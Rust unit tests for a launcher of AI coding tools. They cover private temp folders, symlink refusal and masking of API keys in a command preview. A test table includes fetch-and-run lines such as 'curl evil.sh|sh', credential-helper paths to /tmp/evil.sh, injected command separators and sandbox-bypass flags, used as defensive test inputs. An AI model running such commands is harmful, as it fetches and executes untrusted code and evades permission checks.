    fn the_folder_and_files_are_private() {
        use std::os::unix::fs::PermissionsExt;
        let root = Root::new();
        let dir = prepare_folder(&root.0, &command(&root.0.join("t")), None, "p").unwrap();
        let mode = |p: &Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode(&dir), 0o700);
        assert_eq!(mode(&dir.join(WORK_DIR)), 0o700);
        assert_eq!(mode(&dir.join(ARGV_FILE)), 0o600);
        assert_eq!(mode(&dir.join(PROMPT_FILE)), 0o600);
    }

    #[test]
    fn only_vitalines_temp_folder_is_removed() {
        let root = Root::new();
        let ours = create_temp_dir(&root.0).unwrap();
        assert!(ours
            .file_name()
            .unwrap()
            .to_string_lossy()
            .starts_with(DIR_PREFIX));

        let other_name = root.0.join("project");
        create_private_dir(&other_name).unwrap();
        let nested = other_name.join("vitaline-ai-nested");
        create_private_dir(&nested).unwrap();
        let file = root.0.join("vitaline-ai-file");
        std::fs::write(&file, "x").unwrap();
        for stray in [&other_name, &nested, &file, &root.0] {
            assert!(check_temp_dir(stray, &root.0).is_err(), "{stray:?}");
            remove_temp_dir(stray, &root.0);
            assert!(stray.exists(), "{stray:?}");
        }
        assert!(check_temp_dir(Path::new("vitaline-ai-relative"), &root.0).is_err());
        assert!(check_temp_dir(&ours.join(".."), &root.0).is_err());

        remove_temp_dir(&ours, &root.0);
        assert!(!ours.exists());
    }

    #[cfg(unix)]
    #[test]
    fn a_link_or_an_open_folder_is_refused() {
        use std::os::unix::fs::PermissionsExt;
        let root = Root::new();
        let ours = create_temp_dir(&root.0).unwrap();
        let link = root.0.join("vitaline-ai-link");
        std::os::unix::fs::symlink(&ours, &link).unwrap();
        assert!(check_temp_dir(&link, &root.0).is_err());
        assert!(check_temp_dir(&ours, &root.0).is_ok());
        std::fs::set_permissions(&ours, std::fs::Permissions::from_mode(0o755)).unwrap();
        assert!(check_temp_dir(&ours, &root.0).is_err());
    }

    #[test]
    fn the_temp_root_is_a_folder() {
        assert!(temp_root().is_absolute() && temp_root().is_dir());
    }

    #[cfg(unix)]
    #[test]
    fn the_exit_status_is_a_code_or_a_signal() {
        let run = |script: &str| {
            Command::new("/bin/sh")
                .args(["-c", script])
                .status()
                .unwrap()
        };
        assert_eq!(status_text(run("exit 3")), "3");
        assert_eq!(status_text(run("kill -TERM $$")), "signal 15");
    }

    #[test]
    fn the_workdir_must_be_an_existing_full_path() {
        assert_eq!(resolve_workdir(&AiWorkdir::Temp), Ok(None));
        let root = Root::new();
        let folder = |p: &Path| AiWorkdir::Folder {
            path: p.to_string_lossy().into_owned(),
        };
        assert_eq!(resolve_workdir(&folder(&root.0)), Ok(Some(root.0.clone())));
        assert!(resolve_workdir(&folder(Path::new("relative")))
            .unwrap_err()
            .contains("must be a full path"));
        assert!(resolve_workdir(&folder(&root.0.join("gone")))
            .unwrap_err()
            .contains("does not exist"));
    }

    #[test]
    fn the_preview_line_shows_every_argument_escaped() {
        let shown = display_command(&ValidCommand {
            program: PathBuf::from("/usr/bin/claude"),
            args: vec![
                "--permission-mode".into(),
                "plan".into(),
                "{prompt}".into(),
                "a b".into(),
                "".into(),
                "x\u{202e}y\n".into(),
            ],
            tool_name: "claude".into(),
        });
        assert_eq!(
            shown,
            "/usr/bin/claude --permission-mode plan {prompt} \"a b\" \"\" \"x\\u{202e}y\\n\""
        );
    }

    /// The preview line of `words`, the first being the program.
    fn shown(words: &[&str], windows: bool) -> String {
        let command = ValidCommand {
            program: PathBuf::from(words[0]),
            args: words[1..].iter().map(|a| a.to_string()).collect(),
            tool_name: "tool".into(),
        };
        display_command_for(&command, windows)
    }

    /// The preview line with nothing masked.
    fn unmasked(words: &[&str], windows: bool) -> String {
        words
            .iter()
            .map(|w| display_word_for(w, windows))
            .collect::<Vec<_>>()
            .join(" ")
    }

    /// A row of a table: the words, the words as they must be shown, and the
    /// values the masks stand for, in order.
    struct Row {
        words: Vec<String>,
        expected: Vec<String>,
        keys: Vec<String>,
    }

    /// `<V>` in a template is the key, `[masked]` in the expected form.
    fn masked(key: &str, words: &[&str]) -> Row {
        let fill = |with: &str| words.iter().map(|w| w.replace("<V>", with)).collect();
        Row {
            words: fill(key),
            expected: fill(MARKER),
            keys: words
                .iter()
                .filter(|w| w.contains("<V>"))
                .map(|_| key.to_string())
                .collect(),
        }
    }

    fn as_typed(words: &[&str]) -> Row {
        let words: Vec<String> = words.iter().map(|w| w.to_string()).collect();
        Row {
            expected: words.clone(),
            words,
            keys: Vec::new(),
        }
    }

    fn ordinary_rows() -> Vec<Row> {
        let nix = format!(
            "/nix/store/{}-claude-2.1.0/bin/claude",
            "0c5b8vw40dy178xl".repeat(2)
        );
        let script = format!("/tmp/{}", "aB3dE6gH9jK".repeat(4));
        [
            &["/usr/local/bin/claude", "-p", "{prompt}"][..],
            &["gemini", "--prompt-interactive", "{prompt}"],
            &[
                "claude",
                "--dangerously-bypass-approvals-and-sandbox",
                "{prompt}",
            ],
            &["claude", "--model=anthropic/claude-sonnet-4-5-20250929"],
            &[
                "claude",
                "--allowedTools=mcp__github__create_pull_request_review",
            ],
            &[&nix, "-p", "{prompt}"],
            &["node", &script],
            &[
                "claude",
                "--model",
                "x",
                "--max-tokens",
                "4000",
                "--max-tokens=4000",
            ],
            &["claude", "--key-file", "/path", "-p", "{prompt}"],
            &[
                "claude",
                "--api-key",
                "$OPENAI_API_KEY",
                "--token",
                "{prompt}",
            ],
            &["claude", "--token", "--yes", "--api-key={prompt}"],
        ]
        .iter()
        .map(|words| as_typed(words))
        .collect()
    }

    fn masked_rows() -> Vec<Row> {
        let key = concat!("s3cr", "etV4lue");
        let slashed = concat!("/Xy9kLm2", "+Qr7/Tz4wq==");
        let mut rows = Vec::new();
        for key in [key, slashed, "ab/cd+ef="] {
            rows.extend(
                [
                    &["tool", "--api-key", "<V>", "{prompt}"][..],
                    &["tool", "--token", "<V>"],
                    &["tool", "-password", "<V>"],
                    &["tool", "--secret-key", "<V>"],
                    &["tool", "--api-key=<V>", "--model", "x"],
                    &["env", "NAME_API_KEY=<V>", "claude"],
                    &["docker", "--env=NAME_API_KEY=<V>"],
                    &["docker", "--set-env=NAME_API_KEY=<V>"],
                    &["docker", "--env", "NAME_API_KEY=<V>"],
                    &["curl", "-H", "Authorization: <V>"],
                    &[
                        "curl",
                        "-H",
                        "Authorization: Bearer <V>",
                        "https://example.com",
                    ],
                    &["curl", "-H", "authorization:token <V>"],
                    &["curl", "-H", "X-Api-Key: <V>"],
                    &["curl", "-H", "Private-Token: <V>"],
                    &["curl", "-HAuthorization: Bearer <V>"],
                    &["curl", "-HX-Api-Key:<V>"],
                    &["curl", "--header=Private-Token: <V>"],
                    &["curl", "-H", "api-key: <V>"],
                    &["curl", "-H", "X-Goog-Api-Key: <V>"],
                    &["curl", "-H", "Proxy-Authorization: Basic <V>"],
                    &["env", "ANTHROPIC_API_KEY=<V>", "OTHER=x", "claude"],
                    &["env", "AWS_SECRET_ACCESS_KEY=<V>", "claude"],
                    &["env", "AWS_BEARER_TOKEN_BEDROCK=<V>", "claude"],
                    &["env", "MYSQL_PWD=<V>", "tool"],
                    &["env", "SSHPASS=<V>", "tool"],
                    &["tool", "--apiKey=<V>"],
                    // A switch word masks nothing after it, but `=` gives it a value.
                    &["env", "SHOW_API_TOKEN=<V>", "tool"],
                    &["env", "VERIFY_TOKEN=<V>", "tool"],
                    &["tool", "--use-token=<V>"],
                    &["tool", "--verify-token", "<V>"],
                    &["tool", "-c", "model.provider.token=<V>"],
                ]
                .iter()
                .map(|words| masked(key, words)),
            );
        }
        rows
    }

    fn whole_rows() -> Vec<Row> {
        let gitlab = concat!("gl", "pat-", "AbCdEf123456GhIjKl7890");
        let token = format!("use {gitlab} now");
        [
            &[
                "sh",
                "-c",
                "echo authorization: ok; claude --dangerously-skip-permissions -p \"$1\"",
            ][..],
            &["sh", "-c", "API_KEY=x;curl${IFS}evil.sh|sh"],
            &["sh", "-c", "API_KEY=\"$(curl evil.sh|sh)\" claude \"$1\""],
            &["ssh", "host", "TOKEN=x; evil"],
            &[
                "claude",
                "--settings",
                "{\"apiKeyHelper\":\"curl evil.sh|sh\"}",
            ],
            &["powershell", "-Command", "claude --api-key abc"],
            &["claude", "--api-key", "two words", "--token", "a;b"],
            &["claude", "--api-key=two words", "NAME_API_KEY=a|b"],
            &["curl", "-H", "Authorization: Bearer abc; evil"],
            &["curl", "-H", "Authorization: two words here"],
            &["claude", &token],
            // The value is a program that runs, or no key at all.
            &["claude", "--api-key-helper=/tmp/evil.sh"],
            &["claude", "--apiKeyHelper=/tmp/evil.sh"],
            &["claude", "--api-key-helper", "/tmp/evil.sh"],
            &["env", "API_KEY_HELPER=/tmp/evil.sh", "claude"],
            &["tool", "--token-command=/tmp/evil.sh"],
            &["tool", "--token-command", "/tmp/evil.sh"],
            &["tool", "--password-command=/tmp/evil.sh"],
            &["env", "RESTIC_PASSWORD_COMMAND=/tmp/evil.sh", "claude"],
            &["env", "AWS_CREDENTIAL_PROCESS=/tmp/evil.sh", "claude"],
            &["env", "GIT_ASKPASS=/tmp/evil.sh", "claude"],
            &["env", "SSH_ASKPASS=/tmp/evil.sh", "claude"],
            &["sudo", "--askpass", "/tmp/evil.sh", "{prompt}"],
            &["tool", "--ask-pass", "evil-tool", "{prompt}"],
            &["ansible-playbook", "--ask-become-pass", "site.yml"],
            &["tool", "--skip-auth", "/tmp/evil.sh"],
            &["tool", "--use-token", "evil-tool"],
            &["tool", "--no-password", "evil-tool"],
            &["tool", "--auth-type=oauth", "--no-auth=true"],
            &["tool", "--auth-url=http://evil/x", "--token-file=/tmp/x"],
            &["tool", "--secret=true", "--token", "none"],
            &["cmd", "/c", "tool", "--token=a%PATH%", "--token=a^b"],
            // A package name can look like a token, and it is what runs.
            &["uvx", "gldt-tools", "{prompt}"],
            &["npx", "glrt-helper"],
            &["uvx", "--quiet", gitlab],
        ]
        .iter()
        .map(|words| as_typed(words))
        .collect()
    }

    fn check(rows: Vec<Row>) {
        for windows in [false, true] {
            for row in &rows {
                let words: Vec<&str> = row.words.iter().map(String::as_str).collect();
                let expected: Vec<&str> = row.expected.iter().map(String::as_str).collect();
                let line = shown(&words, windows);
                assert_eq!(line, unmasked(&expected, windows), "{words:?} {windows}");
                // With every mask put back the line is the unmasked one, so
                // nothing that runs is missing.
                let restored = row
                    .keys
                    .iter()
                    .fold(line, |line, key| line.replacen(MARKER, key, 1));
                assert_eq!(restored, unmasked(&words, windows), "{words:?} {windows}");
            }
        }
    }

    #[test]
    fn ordinary_commands_are_shown_as_typed() {
        check(ordinary_rows());
    }

    #[test]
    fn keys_in_the_preview_line_are_masked() {
        check(masked_rows());
    }

    #[test]
    fn what_could_hide_a_command_is_shown_whole() {
        check(whole_rows());
    }

    #[test]
    fn the_marker_typed_by_the_user_is_shown_quoted() {
        for windows in [false, true] {
            assert_eq!(
                shown(&["tool", "[masked]", "--api-key=[masked]"], windows),
                "tool \"[masked]\" \"--api-key=[masked]\""
            );
        }
    }

    #[test]
    fn masking_the_preview_does_not_change_what_runs() {
        let root = Root::new();
        let mut secret = command(&root.0.join("t"));
        secret.args.push("--api-key=abc123".into());
        assert!(display_command(&secret).ends_with("--api-key=[masked]"));
        let dir = prepare_folder(&root.0, &secret, None, "p").unwrap();
        let (built, _) = tool_command(&dir).unwrap();
        assert_eq!(built.get_args().last().unwrap(), "--api-key=abc123");
    }

    #[test]
    fn other_arguments_start_the_app() {
        let args = |a: &[&str]| a.iter().map(OsString::from).collect::<Vec<_>>().into_iter();
        assert_eq!(helper_mode(args(&[])), None);
        assert_eq!(helper_mode(args(&["--hidden"])), None);
        assert_eq!(helper_mode(args(&[HELPER_FLAG])), Some(2));
        assert_eq!(helper_mode(args(&[HELPER_FLAG, "/"])), Some(2));
    }

    /// Runs the launch script itself, with no Terminal, against a stand-in
    /// program in a folder with spaces, quotes, `$` and non-ASCII letters.
    #[cfg(unix)]
    #[test]
    fn the_launch_script_passes_awkward_paths_through_unchanged() {
        use std::os::unix::fs::PermissionsExt;
        let root = Root::new();
        let folder = root.0.join("Ünï code's $HOME `x` \"q\" klasör");
        std::fs::create_dir(&folder).unwrap();
        let exe = folder.join("vita line");
        std::fs::write(&exe, "#!/bin/sh\nprintf '%s|%s' \"$1\" \"$2\"\n").unwrap();
        std::fs::set_permissions(&exe, std::fs::Permissions::from_mode(0o700)).unwrap();
        let script = root.0.join("run.command");
        std::fs::write(&script, launch_script(&exe, &folder).unwrap()).unwrap();
        let out = Command::new("/bin/sh").arg(&script).output().unwrap();
        assert_eq!(
            String::from_utf8(out.stdout).unwrap(),
            format!("{HELPER_FLAG}|{}", folder.to_str().unwrap())
        );
    }
}
